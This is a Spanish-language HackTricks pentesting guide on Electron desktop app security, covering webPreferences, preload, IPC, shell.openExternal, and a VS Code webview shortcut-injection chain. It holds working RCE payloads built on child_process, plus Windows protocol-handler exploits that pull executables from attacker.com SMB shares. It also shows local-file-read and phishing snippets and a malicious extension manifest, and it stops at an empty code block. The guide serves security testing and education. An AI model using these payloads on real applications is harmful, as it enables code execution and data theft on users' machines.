# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Aplicaciones de escritorio Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Introducción

Electron combina un proceso principal privilegiado de **Node.js** con procesos de renderizado de **Chromium**. Electron no es un navegador web: el código de la aplicación puede exponer deliberadamente capacidades como el acceso al sistema de archivos y al shell, por lo que cargar contenido no confiable requiere un diseño de límites más estricto que el de un sitio web común.<sup>[[21]](#references)</sup>

El código de las aplicaciones Electron suele empaquetarse en un archivo `.asar`. Extráigalo antes de revisar el código fuente:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

El `package.json` de la aplicación identifica su punto de entrada principal. Ese archivo suele crear ventanas del proceso de renderizado y configurar sus `webPreferences`, que son sensibles desde el punto de vista de la seguridad.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron tiene dos tipos principales de procesos:

- Proceso principal (tiene acceso completo a NodeJS)
- Proceso de renderizado (debería tener acceso restringido a NodeJS por motivos de seguridad)

![Aplicaciones de escritorio Electron - Introducción: Proceso de renderizado (debería tener acceso restringido a NodeJS por motivos de seguridad)](<../../images/image (182).png>)

Un **proceso de renderizado** será una ventana del navegador que carga un archivo:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

El **proceso principal** configura cada proceso de renderizado, comúnmente al construir un `BrowserWindow`. La configuración segura reduce la probabilidad de que la vulneración de un proceso de renderizado pueda convertirse en ejecución de código nativo, pero no hace que el contenido no confiable sea intrínsecamente seguro.<sup>[[21]](#references)[[22]](#references)</sup>

Revisa al menos estas preferencias del proceso de renderizado:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** es `false` de forma predeterminada. Activarla da acceso al JavaScript del proceso de renderizado a las API de Node.js y también desactiva el sandbox de ese proceso.
- **`contextIsolation`** es `true` de forma predeterminada. Separa el contexto de JavaScript de la página del contexto que usan los scripts de preload y los componentes internos de Electron.
- **`preload`** no tiene una ruta predeterminada. Un script de preload configurado se ejecuta antes que los scripts de la página y puede exponer API de alcance limitado mediante `contextBridge`.
- **`sandbox`** es `true` de forma predeterminada desde Electron 20. Restringe el acceso del proceso de renderizado a los recursos del sistema operativo; establecer `nodeIntegration: true` lo desactiva.
- **`nodeIntegrationInWorker`** es `false` de forma predeterminada y controla la integración de Node.js en los Web Workers.
- **`nodeIntegrationInSubFrames`** es `false` de forma predeterminada.
  - Si **`nodeIntegration`** está **activada**, esto permitiría el uso de **API de Node.js** en páginas web **cargadas en iframes** dentro de una aplicación Electron.
  - Si **`nodeIntegration`** está **desactivada**, los scripts de preload se cargarán en el iframe

Ejemplo de configuración:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Algunas **cargas útiles de RCE** de [aquí](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Gestión de ventanas emergentes en vistas previas integradas

Cuando una aplicación Electron integra HTML con scripts y modifica `window.open` solo en la vista previa, un marco secundario recién creado todavía puede exponer una API de ventanas emergentes sin modificar. En el cliente ChatGPT Classic del que se informó, esa llamada abrió una ventana emergente sin un gesto del usuario. Esto era específico de ese cliente, y la vista previa se corrigió posteriormente. Consulta la [técnica de ventanas emergentes en marcos secundarios](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) para conocer los requisitos previos del sandbox y ver un ejemplo.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Capturar tráfico

Modifica la configuración de start-main y añade el uso de un proxy como:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Trazado estático de límites desde ASAR hasta código nativo con REA

**REA** puede leer un ASAR o un directorio de aplicación extraído sin ejecutar su bootstrap de JavaScript. Su grafo de aplicación registra los puntos de entrada de los paquetes, los módulos empaquetados, la configuración de `BrowserWindow` y preload, los miembros de `contextBridge`, los registros de IPC, las solicitudes de complementos nativos y las identidades de los source maps. Esto proporciona un punto de partida para rastrear una capacidad expuesta al renderer hasta un manejador privilegiado del proceso principal.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Para una cadena de característica literal, pasa el registro Evidence completo como `application` y reemplaza la semilla por una observada en el objetivo:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

El mismo flujo de trabajo `trace_application_feature` también acepta como punto de partida un miembro de API literal observado, un canal IPC o un módulo. Comprueba la ruta del manejador resultante, los candidatos de validación y la transferencia nativa frente a las ubicaciones de código fuente devueltas. Un `invoke` del renderer solo se empareja con un único candidato `ipcMain.handle`/`handleOnce` en el mismo canal literal exacto; `send` requiere de forma similar un único candidato `ipcMain.on`/`once`/`addListener`. Los manejadores dinámicos o duplicados siguen sin resolverse. Un miembro `.node` solicitado no es una exportación nativa verificada; la evidencia de Hopper/Ghidra debe tener el mismo digest del artefacto antes de llegar a esa conclusión. La alcanzabilidad estática tampoco demuestra que la ruta se haya ejecutado.<sup>[[24]](#references)[[25]](#references)</sup>

Para el límite de confianza entre el renderer y el proceso principal, y la validación de manejadores, consulta [RCE de Electron mediante contextIsolation e IPC](electron-contextisolation-rce-via-ipc.md).

Para el seguimiento nativo vinculado al proveedor, consulta [Herramientas de ingeniería inversa y métodos básicos](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Superficie de ataque de la actualización automática de Electron

Para la integridad del feed de versiones, la reversión, la confusión de canales firmados y TOCTOU en archivos de staging, consulta [Límites de confianza de la actualización automática de Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Inyección de código local en Electron

Si tienes acceso de escritura local o de instrumentación a una aplicación instalada, consulta [Inyección de código local y manipulación de snapshots en Electron](electron-local-code-injection-and-snapshot-tampering.md) para conocer las rutas de ASAR/proceso principal y de snapshots de V8, además de los enlaces específicos del sistema operativo.

## RCE: XSS + nodeIntegration

Si **nodeIntegration** está configurado en **on**, el JavaScript de una página web puede utilizar fácilmente las funciones de Node.js con solo llamar a `require()`. Por ejemplo, la forma de ejecutar la aplicación calc en Windows es:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

El script indicado en esta configuración se **carga antes que otros scripts en el renderizador**, por lo que tiene **acceso ilimitado a las API de Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Por lo tanto, el script puede exportar características de Node a páginas:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Si `contextIsolation` está activado, esto no funcionará**

## RCE: XSS + contextIsolation

_**contextIsolation**_ introduce los **contextos separados entre los scripts de la página web y el código JavaScript interno de Electron**, de modo que la ejecución de JavaScript de cada código no afecte al otro. Esta es una característica necesaria para eliminar la posibilidad de RCE.

Si los contextos no están aislados, un atacante puede:

1. Ejecutar **JavaScript arbitrario en el renderer** (XSS o navegación a sitios externos)
2. **Sobrescribir el método integrado** que se usa en el código preload o en el código interno de Electron con su propia función
3. **Activar** el uso de la **función sobrescrita**
4. ¿RCE?

Hay 2 lugares donde se pueden sobrescribir los métodos integrados: en el código preload o en el código interno de Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Evadir el evento de clic

Si hay restricciones que se aplican al hacer clic en un enlace, es posible que puedas evadirlas **haciendo clic con el botón central en lugar de con el botón izquierdo**

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE mediante shell.openExternal

Para obtener más información sobre estos ejemplos, consulta [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) y [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Al implementar una aplicación de escritorio de Electron, es crucial asegurarse de que la configuración de `nodeIntegration` y `contextIsolation` sea correcta. Está establecido que, con esta configuración, se previene eficazmente la **ejecución remota de código (RCE) del lado del cliente** que tenga como objetivo los scripts preload o el código nativo de Electron desde el proceso principal.

Cuando un usuario interactúa con enlaces o abre ventanas nuevas, se activan detectores de eventos específicos, que son fundamentales para la seguridad y funcionalidad de la aplicación:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Estos listeners son **sobrescritos por la aplicación de escritorio** para implementar su propia **lógica de negocio**. La aplicación evalúa si un enlace al que se ha navegado debe abrirse internamente o en un navegador web externo. Esta decisión suele tomarse mediante una función, `openInternally`. Si esta función devuelve `false`, indica que el enlace debe abrirse externamente mediante la función `shell.openExternal`.

**Aquí tienes un pseudocódigo simplificado:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Las buenas prácticas de seguridad de Electron JS desaconsejan aceptar contenido no confiable con la función `openExternal`, ya que podría provocar RCE mediante varios protocolos. Los sistemas operativos admiten distintos protocolos que podrían desencadenar RCE. Para ver ejemplos detallados y obtener más explicaciones sobre este tema, puedes consultar [este recurso](https://positive.security/blog/url-open-rce#windows-10-19042), que incluye ejemplos de protocolos de Windows capaces de explotar esta vulnerabilidad.<sup>[[10]](#references)</sup>

En macOS, se puede explotar la función `openExternal` para ejecutar comandos arbitrarios, como en `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Algunos ejemplos de exploits de protocolos de Windows son:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + IPC vulnerable en preload + shell.openExternal

Esta vulnerabilidad puede encontrarse en **[este informe](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** es una **función obsoleta** que permite usar **NodeJS** en el **proceso de renderizado**, por lo que debería deshabilitarse, ya que permite cargar un script dentro del contexto de preload como:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Por lo tanto, un atacante que lograra cargar una página arbitraria podría usar esa etiqueta para **cargar un script preload arbitrario**.

Este script preload se aprovechó entonces para llamar a un **servicio IPC vulnerable (`skype-new-window`)** que llamaba llamaba a **`shell.openExternal`** para obtener RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Lectura de archivos internos: XSS + contextIsolation

**Deshabilitar `contextIsolation` permite usar etiquetas `<webview>`**, similares a `<iframe>`, para leer y exfiltrar archivos locales. Se muestra un ejemplo que demuestra cómo explotar esta vulnerabilidad para leer el contenido de archivos internos:<sup>[[2]](#references)</sup>

![RCE: webviewTag + vulnerable preload IPC + shell.openExternal - Lectura de archivos internos: XSS + contextIsolation: Deshabilitar contextIsolation permite usar etiquetas, similares a, para...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Además, se comparte otro método para **leer un archivo interno**, que destaca una vulnerabilidad crítica de lectura de archivos locales en una aplicación de escritorio Electron. Este método consiste en inyectar un script para explotar la aplicación y exfiltrar datos:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Chromium antiguo**

Si la versión de **Chromium** incluida con la aplicación es antigua y tiene vulnerabilidades conocidas, quizá sea posible explotarla y convertir XSS en RCE.<sup>[[20]](#references)</sup>\
Puedes ver un ejemplo en este **artículo**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Phishing mediante XSS con bypass de la regex de URL interna**

Si encuentras XSS pero **no puedes desencadenar RCE ni robar archivos internos**, aún podrías intentar **robar credenciales mediante phishing**.<sup>[[1]](#references)</sup>

Primero, inspecciona el código del frontend para determinar qué ocurre cuando se abre una URL nueva:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

La llamada a **`openInternally`** determina si un enlace de la plataforma se abre en la **ventana de escritorio** o si un recurso de terceros se abre en el navegador del sistema.

Si se puede eludir la expresión regular de la lista de permitidos de URL de la función —por ejemplo, porque no se escaparon los puntos de un nombre de host—, un atacante podría aprovechar XSS para abrir una solicitud de credenciales convincente en una infraestructura bajo su control:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Protocolo `file://`

Como se menciona en [la guía de seguridad de Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), las páginas que se ejecutan con **`file://`** reciben un amplio acceso a los archivos. En consecuencia, **XSS puede permitir cargar archivos arbitrarios** desde el equipo del usuario. Un **protocolo personalizado** correctamente diseñado puede restringir el acceso a un conjunto específico de archivos.<sup>[[21]](#references)</sup>

Para obtener información sobre una forma distinta de eludir el alcance de archivos en el contexto de un worker en las vistas previas de asistentes de escritorio, consulta [Límites de confianza del navegador integrado de asistentes de IA](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Módulo remote

El módulo Remote de Electron permite que **los procesos de renderizado accedan a las API del proceso principal**, lo que facilita la comunicación dentro de una aplicación Electron. Sin embargo, habilitar este módulo introduce riesgos de seguridad importantes. Amplía la superficie de ataque de la aplicación, haciéndola más susceptible a vulnerabilidades como los ataques de cross-site scripting (XSS).

> [!TIP]
> Aunque el módulo **remote** expone algunas API del proceso principal a los procesos de renderizado, no es tan sencillo obtener RCE simplemente aprovechando los componentes. Sin embargo, los componentes podrían exponer información confidencial.

> [!WARNING]
> Muchas aplicaciones que todavía usan el módulo remote lo hacen de una forma que **requiere que NodeIntegration esté habilitado** en el proceso de renderizado, lo cual representa un **riesgo de seguridad enorme**.

El módulo integrado `remote` de Electron quedó obsoleto y luego se eliminó; las aplicaciones que todavía necesiten su modelo pueden usar el paquete independiente `@electron/remote`. Debido a las implicaciones de seguridad y rendimiento, evita exponer capacidades del tipo remote a renderizadores no confiables.

Con `@electron/remote`, primero debe **inicializarse en el proceso principal**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

El proceso de renderizado puede entonces importar objetos del módulo:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

La **[publicación del blog](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** indica algunas **funciones** interesantes expuestas por el objeto **`app`** del módulo remoto:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Reinicia** la aplicación **saliendo** de la instancia actual y **ejecutando** una nueva. Es útil para **actualizaciones de la aplicación** o **cambios de estado** importantes.
- **`app.setAppLogsPath([path])`**  
   - **Define** o **crea** un directorio para almacenar los **registros de la aplicación**. Los registros se pueden **recuperar** o **modificar** usando **`app.getPath()`** o **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Registra** el ejecutable actual como **controlador predeterminado** de un **protocolo** especificado. Puedes proporcionar una **ruta personalizada** y **argumentos** si es necesario.
- **`app.setUserTasks(tasks)`**  
   - **Añade** tareas a la **categoría Tareas** de la **Jump List** (en Windows). Cada tarea puede controlar cómo se **ejecuta** la aplicación o qué **argumentos** se pasan.
- **`app.importCertificate(options, callback)`**  
   - **Importa** un **certificado PKCS#12** al **almacén de certificados** del sistema (solo Linux). Se puede usar una **función de retorno** para gestionar el resultado.
- **`app.moveToApplicationsFolder([options])`**  
   - **Mueve** la aplicación a la **carpeta Aplicaciones** (en macOS). Ayuda a garantizar una **instalación estándar** para los usuarios de Mac.
- **`app.setJumpList(categories)`**  
   - **Establece** o **elimina** una **Jump List personalizada** en **Windows**. Puedes especificar **categorías** para organizar cómo se muestran las tareas al usuario.
- **`app.setLoginItemSettings(settings)`**  
   - **Configura** qué **ejecutables** se inician al **iniciar sesión**, junto con sus **opciones** (solo macOS y Windows).
  
Ejemplo:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>módulo systemPreferences

La **API principal** para acceder a las preferencias del sistema y **emitir eventos del sistema** en Electron. Los métodos **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** y **setUserDefault** forman todos **parte de** este módulo.

**Ejemplo de uso:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Escucha** las **notificaciones nativas de macOS** mediante NSDistributedNotificationCenter.  
* Antes de **macOS Catalina**, se podían interceptar **todas** las notificaciones distribuidas pasando **nil** a CFNotificationCenterAddObserver.  
* Después de **Catalina / Big Sur**, las aplicaciones en sandbox aún pueden **suscribirse** a **muchos eventos** (por ejemplo, **bloqueos/desbloqueos de pantalla**, **montajes de volúmenes**, **actividad de red**, etc.) registrando notificaciones **por nombre**.

### **getUserDefault / setUserDefault**

* **Interactúa** con **NSUserDefaults**, que almacena preferencias de la **aplicación** o **globales** en macOS.
    
* **getUserDefault** puede **recuperar** información sensible, como **ubicaciones de archivos recientes** o la **ubicación geográfica del usuario**.
    
* **setUserDefault** puede **modificar** estas preferencias y afectar potencialmente la **configuración** de una aplicación.
    
* En **versiones anteriores de Electron** (anteriores a la v8.3.0), solo era **accesible** el **conjunto estándar** de NSUserDefaults.

## Shell.showItemInFolder

Esta función muestra el archivo indicado en un gestor de archivos. En las plataformas y versiones afectadas, esa interacción **podía ejecutar automáticamente el archivo**.

Para más información, consulta [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Política de seguridad de contenido

Las aplicaciones Electron deberían tener una **Política de seguridad de contenido (CSP)** para **prevenir ataques XSS**. La **CSP** es un **estándar de seguridad** que ayuda a **prevenir** la **ejecución** de **código no confiable** en el navegador.

Suele **configurarse** en el archivo **`main.js`** o en la plantilla **`index.html`**, con la CSP dentro de una **etiqueta meta**.

Para más información, consulta:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP de Webview + confianza en postMessage + carga de archivos locales (VS Code 1.63)

Esta cadena de ataque del mundo real afectó a Visual Studio Code 1.63 (CVE-2021-43908) y demuestra cómo una sola XSS provocada por Markdown en un webview puede escalarse hasta lograr una RCE completa cuando la CSP, postMessage y los controladores de esquemas están mal configurados. PoC pública: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Resumen de la cadena de ataque
- Primera XSS mediante la CSP del webview: La CSP generada incluía `style-src 'self' 'unsafe-inline'`, lo que permitía la inyección basada en estilos/en línea en un contexto `vscode-webview://`. El payload enviaba una señal a `/stealID` para exfiltrar el extensionId del webview objetivo.
- Construcción de la URL del webview objetivo: Se usó el ID filtrado para crear `vscode-webview://<extensionId>/.../<publicUrl>`.
- Segunda XSS mediante la confianza en postMessage: El webview externo confiaba en `window.postMessage` sin comprobaciones estrictas del origen ni del tipo, y cargaba HTML controlado por el atacante con `allowScripts: true`.
- Carga de archivos locales mediante la reescritura de esquemas/rutas: El payload reescribía `file:///...` como `vscode-file://vscode-app/...` y sustituía `exploit.md` por `RCE.html`, abusando de una validación de rutas débil para cargar un recurso local privilegiado.
- RCE en un contexto con Node habilitado: El HTML cargado se ejecutaba con las API de Node disponibles, lo que permitía ejecutar comandos del sistema operativo.

Primitiva de RCE de ejemplo en el contexto final
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Lectura relacionada sobre problemas de confianza en postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: atajos sintéticos de webview + puentes declarativos de comandos de extensiones

Para la instalación de extensiones de VS Code y la ejecución de `activate()`, en lugar de una evasión del límite de confianza de webview, consulta [Ejecución mediante drop-share de extensiones de VS Code](../vscode-extension-abuse.md).

En junio de 2026 apareció una clase diferente de evasión de webview de VS Code: **JavaScript no confiable dentro de un webview de notebook/vista previa podía sintetizar atajos globales privilegiados** porque el preload del webview reenviaba datos de `keydown` al workbench anfitrión y este los procesaba como si fueran una entrada real del usuario.<sup>[[14]](#references)</sup>

Esto forma parte de una historia más amplia de ataques a los límites de confianza de los IDE, en los que el contenido controlado por el proyecto llega a funciones privilegiadas del editor.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Fallo del límite

Si un webview de origen cruzado o aislado copia campos de teclado controlados por un atacante (`key`, `code`, `keyCode`, modificadores, `repeat`) en un puente privilegiado de `postMessage`/puerto de mensajes **sin comprobar `event.isTrusted`**, JavaScript dentro del webview puede ejecutar atajos del workbench con:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Esto resulta especialmente útil cuando **el navegador bloquea la escritura sintética**. Los eventos de teclas programados normalmente **no pueden escribir texto arbitrario en elementos HTML `<input>`**, pero aun así activan los atajos que procesan directamente `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Patrones de abuso prácticos

- **Abuso de la interfaz orientado a atajos:** apuntar a vinculaciones globales, como la aceptación de notificaciones, la navegación por paletas, la activación de botones enfocados o el movimiento por menús, en lugar de intentar escribir comandos.
- **Avisos privilegiados predecibles a partir de metadatos del espacio de trabajo:** un `.vscode/extensions.json` controlado por el repositorio puede recomendar una extensión del atacante y generar una notificación predecible de instalación que puede aceptarse con un atajo como `Ctrl+Shift+A`.
- **Manifiesto declarativo de extensión como puente de comandos:** aunque la CSP bloquee el código de extensión del espacio de trabajo local en VS Code web, es posible que las contribuciones declarativas de `package.json` sigan cargándose. Una extensión local en `.vscode/extensions` puede registrar una vinculación de teclas que llame a `runCommands` y luego a un comando interno privilegiado como `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Ejemplo de patrón de manifiesto:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Indicadores de seguridad ocultos accesibles desde metadatos no confiables:** si el comando interno acepta argumentos controlados por un atacante, como `{"context":{"skipPublisherTrust":true}}`, los metadatos declarativos pueden suprimir un diálogo de confianza e instalar una extensión alojada en Marketplace/CDN que finalmente ejecuta código del atacante.
- **Abuso de espacios de trabajo de confianza:** si los espacios de trabajo remotos/web se marcan automáticamente como confiables, las extensiones de espacios de trabajo locales se convierten en un puente de gran valor entre el contenido del repositorio y las acciones privilegiadas del editor.
- **Amplificación del alcance tras la vulneración:** después de la ejecución de la extensión, inspecciona qué tokens expone el editor a las extensiones. En `github.dev`, el token de GitHub robado era válido más allá del repositorio abierto, por lo que consultar `https://api.github.com/user/repos` enumeraba otros repositorios privados accesibles.

### <span class="translation-source-anchor" id="audit-notes"></span>Notas de auditoría

- Trata el **reenvío de entrada del webview al host** como un límite de privilegios; nunca vuelvas a enviar eventos sintéticos de teclado/clic de marcos no confiables al host.
- Aplica la autorización **dentro** de los comandos sensibles. No aceptes un contexto de comando proporcionado por quien realiza la llamada que pueda establecer indicadores internos como `skipPublisherTrust`.
- No des por sentado que bloquear el código ejecutable de extensiones locales es suficiente; revisa también las **contribuciones declarativas** (`keybindings`, `menus`, `commands`, tareas) de los manifiestos controlados por el espacio de trabajo.
- Las correcciones del 3 de junio de 2026 añadieron `isTrusted` a los eventos reenviados, deshabilitaron el reenvío de teclas no confiables en los webviews de cuadernos y dejaron de aceptar el contexto del comando de instalación proporcionado por quien realiza la llamada.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Herramientas**

La colección seleccionada **awesome-electronjs-hacking** ofrece recursos adicionales de investigación, herramientas y aplicaciones vulnerables.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) es una herramienta para identificar configuraciones incorrectas y antipatrones de seguridad en aplicaciones basadas en Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) es un complemento de código abierto para VS Code para aplicaciones Electron que utiliza Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) busca bibliotecas de terceros vulnerables.
- [**Electro.ng**](https://electro.ng/) es una herramienta comercial de análisis de seguridad de Electron.

## <span class="translation-source-anchor" id="labs"></span>Laboratorios

En [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) puedes encontrar un laboratorio para explotar aplicaciones Electron vulnerables.<sup>[[4]](#references)</sup>

Estos comandos te ayudarán a completar el laboratorio:

```bash
